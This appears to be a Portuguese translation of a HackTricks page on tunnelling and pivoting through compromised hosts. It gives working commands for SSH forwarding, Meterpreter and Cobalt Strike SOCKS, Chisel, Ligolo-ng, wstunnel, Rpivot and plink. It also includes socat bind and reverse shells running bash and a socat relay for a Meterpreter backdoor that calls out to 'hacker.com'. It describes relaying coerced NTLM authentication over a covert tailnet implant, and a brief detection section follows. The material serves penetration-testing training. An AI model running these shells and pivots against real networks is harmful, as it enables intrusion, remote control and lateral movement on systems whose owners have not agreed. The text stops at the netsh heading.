# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunelamento e encaminhamento de portas

{{#include ../banners/hacktricks-training.md}}

Para disponibilizar um serviço HTTP ou TCP local por meio de um retransmissor público, consulte [exposição de serviços locais à internet](expose-local-to-the-internet.md). Este capítulo aborda o encaminhamento e o pivoteamento entre hosts.

## <span class="translation-source-anchor" id="nmap-tip"></span>Dica do Nmap

> [!WARNING]
> O suporte do Nmap a proxies é limitado a conexões TCP e não afeta as verificações de ping, portas ou detecção de SO. Quando o scanner está atrás de um proxy SOCKS, **desative a descoberta de hosts** (`-Pn`) e use uma **verificação de conexão TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Anfitrião -> Salto -> InternoA -> InternoB**

O comando final usa as opções `-u` e `-i` do Evil-WinRM para identificar a conta e o host WinRM; a porta WinRM padrão é 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

O OpenSSH pode encaminhar conexões X11, portas TCP arbitrárias e sockets de domínio Unix pelo canal criptografado.<sup>[[6]](#references)</sup>

Conexão gráfica SSH (X)

`-Y` ativa o encaminhamento X11 confiável e `-C` solicita a compactação dos dados encaminhados.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Porta a porta remota

Abrir uma nova porta no servidor SSH --> Outra porta

O encaminhamento remoto (`-R`) escuta no servidor SSH e conecta ao lado local; o endereço de vinculação explícito controla quais interfaces podem acessar esse listener.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### <span class="translation-source-anchor" id="port2port"></span>Porta a porta

Porta local --> Host comprometido (SSH) --> Third_box:Port

O encaminhamento local (`-L`) escuta no cliente e conecta ao destino a partir do lado do servidor SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Porta para rede de hosts (proxychains)

Porta local --> Host comprometido (SSH) --> Qualquer lugar

O encaminhamento dinâmico (`-D`) cria um listener SOCKS4/SOCKS5 local, cujas conexões são abertas a partir do lado remoto.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Vários saltos com ProxyJump

`-J`/`ProxyJump` conecta-se ao destino por meio de um ou mais hosts de salto separados por vírgulas. As opções de encaminhamento continuam pertencendo à conexão SSH final, portanto o listener SOCKS abaixo abre conexões com destinos a partir de `internal-target`, e não do primeiro bastion. Isso evita fazer login em um host intermediário e iniciar um segundo cliente SSH nele.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

As opções específicas para máquinas intermediárias devem ser colocadas em `~/.ssh/config`; a configuração de linha de comando destinada ao host de destino não é aplicada automaticamente aos hosts intermediários.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Encaminhamento reverso de portas

Isso é útil para obter shells reversos de hosts internos através de uma DMZ até o seu host:

A configuração `GatewayPorts` do servidor controla se um encaminhamento remoto pode se associar a endereços além do loopback; o padrão é `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Túnel VPN

Este exemplo baseado em root cria dispositivos de túnel em ambos os hosts. O servidor precisa permitir o encaminhamento tun e a conta selecionada deve ter acesso ao dispositivo tun; `PermitRootLogin yes` é uma maneira de usar a conta `root` neste caso.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Ative o encaminhamento no lado do servidor

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Defina uma nova rota no lado do cliente

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Segurança – ataque Terrapin (CVE-2023-48795)**  
> O OpenSSH 9.6 adicionou uma extensão strict-KEX para combater o ataque de integridade no início do transporte, conhecido como Terrapin. Sempre que possível, atualize ambos os pares e siga as orientações do fornecedor para implementações mais antigas, em vez de presumir que um canal encaminhado está protegido apenas pela versão.<sup>[[8]](#references)</sup>

## SSHUTTLE

Você pode **tunelar** todo o **tráfego** para uma **sub-rede** através de um host usando **ssh** .\
Por exemplo, encaminhar todo o tráfego destinado a 10.10.10.0/24

O `sshuttle` oferece proxy transparente por SSH e permite selecionar sub-redes e um comando SSH personalizado, como mostrado abaixo.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Conecte-se com uma chave privada

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

O `portfwd` do Metasploit oferece suporte a encaminhamentos locais e remotos, enquanto o módulo de proxy SOCKS foi projetado para funcionar com rotas de sessão ou `autoroute` e, nestes exemplos, escuta na porta 1080 por padrão.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### <span class="translation-source-anchor" id="port2port-1"></span>Porta a porta

Porta local --> Host comprometido (sessão ativa) --> Terceiro_host:Porta

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Outra maneira:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

O Beacon do Cobalt Strike pode retransmitir conexões SOCKS4a/SOCKS5 através de um Beacon; `rportfwd` se associa ao host comprometido, enquanto `rportfwd_local` inicia a conexão com o destino a partir do cliente Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Proxy SOCKS

Abra uma porta no Team Server nas interfaces que devem encaminhar o tráfego pelo Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Neste caso, a **porta é aberta no host do Beacon**, não no Team Server, e o tráfego é enviado ao Team Server e, de lá, ao host:porta indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

O manual de encaminhamento reverso observa o seguinte comportamento:<sup>[[14]](#references)</sup>

- O encaminhamento reverso de porta do Beacon foi projetado para **tunelar o tráfego até o Team Server, não para retransmiti-lo entre máquinas individuais**.
- O tráfego é **tunelado dentro do tráfego C2 do Beacon**, incluindo links P2P.
- Portas altas geralmente evitam as restrições de portas privilegiadas, mas as políticas do sistema operacional de destino e os serviços que já estão escutando continuam valendo.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port no dispositivo

> [!WARNING]
> Neste caso, a **porta é aberta no host do Beacon**, não no Team Server, e o **tráfego é enviado ao cliente do Cobalt Strike** (não ao Team Server) e, de lá, ao host:porta indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Sobreposição em espaço de usuário com Yggdrasil usando yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) conecta-se à malha IPv6 criptografada do Yggdrasil sem uma interface TUN ou privilégios de administrador. Ele fornece um listener SOCKS5 local para conexões à sobreposição e encaminhamento TCP em ambas as direções.<sup>[[64]](#references)</sup> Um pivot precisa conseguir alcançar um peer configurado, e o endpoint do operador também precisa ingressar na malha para alcançar seu endereço na sobreposição.<sup>[[65]](#references)</sup>

Gere uma configuração e adicione um URI de peer acessível à seção `Peers`, depois escolha o listener SOCKS ou o modo de exposição de porta remota.<sup>[[64]](#references)[[65]](#references)</sup> Este último expõe um serviço vinculado a `127.0.0.1:8080` na porta `18080` do endereço Yggdrasil do nó, não na Internet comum. Em uma malha pública, outros nós da sobreposição podem alcançar o serviço exposto; portanto, uma conexão de peer não é uma barreira de controle de acesso.<sup>[[64]](#references)[[66]](#references)</sup> Os comandos abaixo são execuções alternativas do mesmo nó.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Um agente Go pode incorporar a pilha em espaço de usuário em vez de iniciar um processo `yggstack` separado. A ESET documentou uma implementação que gerava uma nova identidade Ed25519 a cada inicialização, alterando seu endereço IPv6 na sobreposição, e definia `NodeInfo` vazio e `NodeInfoPrivacy` para limitar os metadados do nó divulgados. Ela se comunicava com um endpoint HTTPS dentro da malha e podia expor um listener TCP local pelo endereço de sobreposição.<sup>[[64]](#references)[[67]](#references)</sup>

A sobreposição pode ocultar o destino final de uma visão comum do tráfego de saída, mas não as conexões de peer nem o endereço IP de origem visível aos peers diretos. Yggdrasil não oferece anonimato.<sup>[[66]](#references)[[67]](#references)</sup> Consulte [privacidade de rede e conectividade anônima](../privacy/network-privacy-and-anonymous-connectivity.md) para entender a diferença entre transporte criptografado e anonimato.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: encaminhamento TCP em espaço de usuário sem conta

Tailcat usa o plano de dados WireGuard/travessia de NAT/DERP do Tailscale sem o plano de controle do Tailscale. Não requer uma conta Tailscale nem privilégios de administrador e não instala rotas no host nem altera o DNS. Ao contrário do [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) ou do [tailnet BOFScale em processo](#bofscale---cdn-fronted-in-process-tailnet), o servidor compartilha um *endereço tailcat* por um canal externo. O cliente usa esse endereço para acessar uma porta servida pelo nó remoto.<sup>[[62]](#references)</sup>

Para um serviço TCP que já esteja escutando na porta `4444` do nó remoto, inicie `serve` nele e passe o endereço exibido para `forward` no cliente. Por padrão, o segundo comando vincula `127.0.0.1:18080`, de modo que um processo local compatível apenas com sockets TCP comuns pode se conectar a essa porta de loopback enquanto o Tailcat transporta o tráfego até a porta remota `4444`.<sup>[[62]](#references)</sup> Os números das portas não são especiais no Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

O endereço contém a chave pública WireGuard do servidor e, por padrão nas versões atuais, uma chave pré-compartilhada. Trate-o como uma credencial: um servidor sem restrições aceita qualquer par que conheça o endereço. Um endereço efêmero deixa de funcionar quando o servidor é encerrado. Uma chave `default` salva faz com que o `serve` simples reutilize um endereço estável em execuções posteriores; portanto, verifique a mensagem de inicialização e restrinja os clientes com `serve --allow` se o endereço puder ficar exposto.<sup>[[62]](#references)</sup>

As conexões podem usar um caminho UDP direto ou um relay DERP. Isso evita a necessidade de um domínio C2 dedicado, mas não faz desaparecer a atividade de rede.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale — tailnet em processo com fronting por CDN

O [BOFScale](https://github.com/NetSPI/BOFscale) executa uma sobreposição Tailscale modificada dentro de um implante C2 do Windows, sem instalar um driver TUN nem um serviço. Seus três componentes são um BOF-PE `c-shared` assíncrono em CGo `tailscaled`, um pequeno BOF-PE em C++ que se comunica com a API local e uma ponte TCP-para-SOCKS5 assíncrona `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 e DERP compatíveis com CDN

Normalmente, o Tailscale usa atualizações HTTP proprietárias para o canal de controle TS2021 baseado em Noise e para o relay DERP. O BOFScale mantém esses fluxos de bytes, mas os transporta em WebSockets RFC 6455, usando `Sec-WebSocket-Protocol: ts2021` ou `derp`, permitindo que uma origem Headscale/DERP controlada pelo operador fique atrás de uma CDN que aceita apenas atualizações WebSocket padrão. O cliente corrigido tenta novamente o TS2021 por WebSockets após HTTP `500`, tenta novamente o DERP após HTTP `426` e faz com que o discador WebSocket do DERP respeite a configuração de proxy do host; o BOF define `TS_DEBUG_DERP_WS_CLIENT=1` para ignorar a primeira tentativa, que se sabe que falhará.<sup>[[53]](#references)[[54]](#references)</sup>

A CDN e o proxy de origem devem preservar as atualizações WebSocket para `/ts2021` e `/derp`, encaminhar `/key` como HTTP comum e desativar os tempos limite internos de leitura/gravação, pois as sessões de relay podem permanecer abertas indefinidamente. A configuração do Headscale fornecida ativa `verify_clients`, publica apenas o mapa DERP incorporado do operador e deixa `derp.urls` vazio para impedir o fallback para relays operados pela Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Daemon em processo e controle por named pipe

Salvo se substituído, o ponto de entrada do BOF inicia `tailscaled` com `-tun=userspace-networking`, `-state mem:` e `-no-logs-no-support` e, em seguida, cria um pipe com nome UUID. Ele redireciona stdout/stderr do Go por um pipe do sistema operacional para a API de saída do Beacon; assim, o daemon completo e o runtime do Go permanecem residentes, mas o estado e os logs não são gravados em um diretório do Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

O cliente leve reproduz a API local HTTP/1.0 do Tailscale por esse pipe. Ele abre o pipe com `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` porque a camada `safesocket` do daemon personifica o cliente do pipe, envia `Tailscale-Cap: 125` e mapeia a API local para `up`, `down`, `status`, anúncio de rotas e operações de desligamento.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Não descarregue um BOF-PE Go mapeado manualmente depois de pedir ao daemon que encerre: goroutines do runtime e do coletor de lixo podem continuar executando em memória que o carregador desmapeia. Execute `tailscaled` em um processo descartável e encerre esse processo para a limpeza final.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Encaminhar tráfego originado no host por SOCKS5 em espaço de usuário

As conexões de entrada do tailnet e as rotas de sub-rede anunciadas funcionam dentro da pilha de rede em espaço de usuário, mas os processos normais no host comprometido não têm uma rota do sistema operacional para a sobreposição. Portanto, `socksportfwd` fica escutando em uma porta TCP acessível pela vítima, negocia SOCKS5 `NO AUTH` com o listener do daemon em `0.0.0.0:1080`, envia `CONNECT` para um destino do tailnet e retransmite os dados nos dois sentidos de forma assíncrona. Quando o destino é um nome MagicDNS, ele usa `ATYP_DOMAIN`, fazendo com que `tailscaled` resolva o nome sem expô-lo ao resolvedor do Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Abaixo está um fluxo operacional mínimo; tanto o nó do operador quanto o implante precisam usar os binários corrigidos, pois o Tailscale padrão não consegue atravessar este projeto com CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

O encaminhamento local pode separar o listener de autenticação aparente da ferramenta de retransmissão: induza uma máquina a se autenticar na porta vinculada do host comprometido e encaminhe o tráfego pelo tailnet até `ntlmrelayx`, e retransmita-o em seguida para AD CS, LDAP, HTTP, SMB ou outro destino compatível. Consulte [Indução de autenticação NTLM por WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) e [Retransmissão ESC8 para AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) para as etapas específicas da vulnerabilidade; o BOFScale é apenas o transporte.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Detecção

Procure a combinação, em vez de um único indicador fraco: um runtime Go em um processo que normalmente não é baseado em Go, um pipe UUID com SDDL permissivo `D:(A;;GA;;;WD)`, um listener SOCKS inesperado em `0.0.0.0:1080` e WebSockets TLS de longa duração para endereços de CDN. Com inspeção TLS, sinalize `Sec-WebSocket-Protocol: derp` ou `ts2021` quando o processo proprietário não for um serviço `tailscaled` autorizado. As regras `bofscale.yar` do repositório fornecem assinaturas de memória para os três componentes BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

O projeto fornece endpoints de túnel web, como `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` e `tunnel.php`; carregue um endpoint compatível antes de iniciar o proxy local.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Você pode baixá-lo na página de lançamentos do [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
O Chisel transporta tráfego TCP/UDP por HTTP usando uma conexão protegida por SSH; use compilações compatíveis de cliente/servidor e verifique a sintaxe de comando da versão selecionada.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>soquetes

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Encaminhamento de portas

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) transporta encaminhamentos estáticos ou dinâmicos por WebSocket, HTTP/2 ou WebTransport (HTTP/3 sobre QUIC). As versões atuais são compatíveis com TCP, UDP, sockets Unix, stdio, SOCKS5, proxy HTTP e listeners de proxy transparente do Linux nos modos direto e reverso.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Pivot SOCKS5 reverso

Execute o servidor no atacante e faça o pivot se conectar de saída com `-R`. Nessa direção, o listener SOCKS5 é criado no **servidor** , enquanto as conexões solicitadas têm origem na rede do **cliente/pivot** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Um encaminhamento estático reverso usa a mesma direção. Por exemplo, o comando a seguir expõe `10.10.10.20:445`, acessível pelo pivot, na porta `8445` do loopback do atacante:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Saída e detalhes de transporte

- Adicione `-p http://user:pass@proxy:8080` ao cliente para atravessar um proxy HTTP explícito. Use `socks5h://127.0.0.1:1080` em clientes como `curl` (ou habilite o DNS via proxy no aplicativo) para que os nomes internos sejam resolvidos além do túnel, em vez de serem expostos ao resolvedor local.<sup>[[52]](#references)</sup>
- `wss://` seleciona WebSocket protegido por TLS. Um cliente `https://` seleciona HTTP/2, mas o buffering ou a conversão para HTTP/1 por proxies reversos/CDNs costuma interromper o fluxo bidirecional; exponha o servidor wstunnel diretamente ao testar esse modo.<sup>[[52]](#references)</sup>
- `wts://` seleciona WebTransport sobre QUIC. Inicie o servidor com `--enable-webtransport` (ou uma URL de escuta `wts://`) e permita UDP na porta de escuta. Esse modo não atravessa um proxy HTTP `CONNECT` convencional, pois esse proxy transporta TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> O projeto upstream alerta para não considerar o certificado autoassinado incorporado como proteção de privacidade. Prefira um certificado personalizado válido junto com `--tls-verify-certificate` (ou mTLS), mantenha os listeners de proxy no loopback, a menos que o acesso remoto seja intencional, e encapsule protocolos já seguros quando a confidencialidade for importante.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

O guia de início rápido do Ligolo-ng documenta uma interface TUN no proxy, a validação da impressão digital do certificado do agente e a configuração de rotas para a rede encapsulada.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tunelamento

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Vinculação e escuta do agente

O Ligolo-ng pode adicionar listeners no agente que encaminham para um endereço do lado do proxy, e o intervalo reservado `240.0.0.0/4` pode ser roteado para alcançar serviços locais do agente.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Acessar as portas locais do agente

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

O Rpivot inicia o túnel reverso a partir da vítima e expõe um proxy SOCKS4 no endereço de loopback do atacante; seu README também documenta credenciais de proxy NTLM e opções de hash.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot por **proxy NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

O Socat combina tipos de endereço como `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` e `PROXY`; os exemplos abaixo combinam esses endpoints documentados.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Shell bind

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell reversa

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### <span class="translation-source-anchor" id="port2port-2"></span>Porta a porta

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Porta a porta através de SOCKS

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter através do Socat com SSL

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Você pode atravessar um **proxy sem autenticação** usando o tipo de endereço `PROXY` documentado pelo socat, executando esta linha em vez da anterior no console da vítima.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Túnel Socat com SSL

**Console /bin/sh**

Crie certificados em ambos os lados: cliente e servidor

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Porta a porta remota

Conecte a porta SSH local (22) à porta 443 do host do atacante

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

O Plink é a ferramenta de conexão por linha de comando do PuTTY, com opções de encaminhamento SSH semelhantes às do `ssh`.<sup>[[22]](#references)</sup>

Use `-P` maiúsculo para a porta SSH. `-pw` é mantido por compatibilidade, mas expõe a senha na lista de processos; prefira autenticação por chave ou `-pwfile` quando possível.<sup>[[22]](#references)[[23]](#references)</sup>

Como esse binário será executado na vítima e é um cliente SSH, abra o serviço SSH e a porta para a conexão reversa; o exemplo a seguir usa `-R` para encaminhar uma porta acessível localmente para a máquina do atacante.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## <span class="translation-source-anchor" id="windows-netsh"></span>netsh do Windows

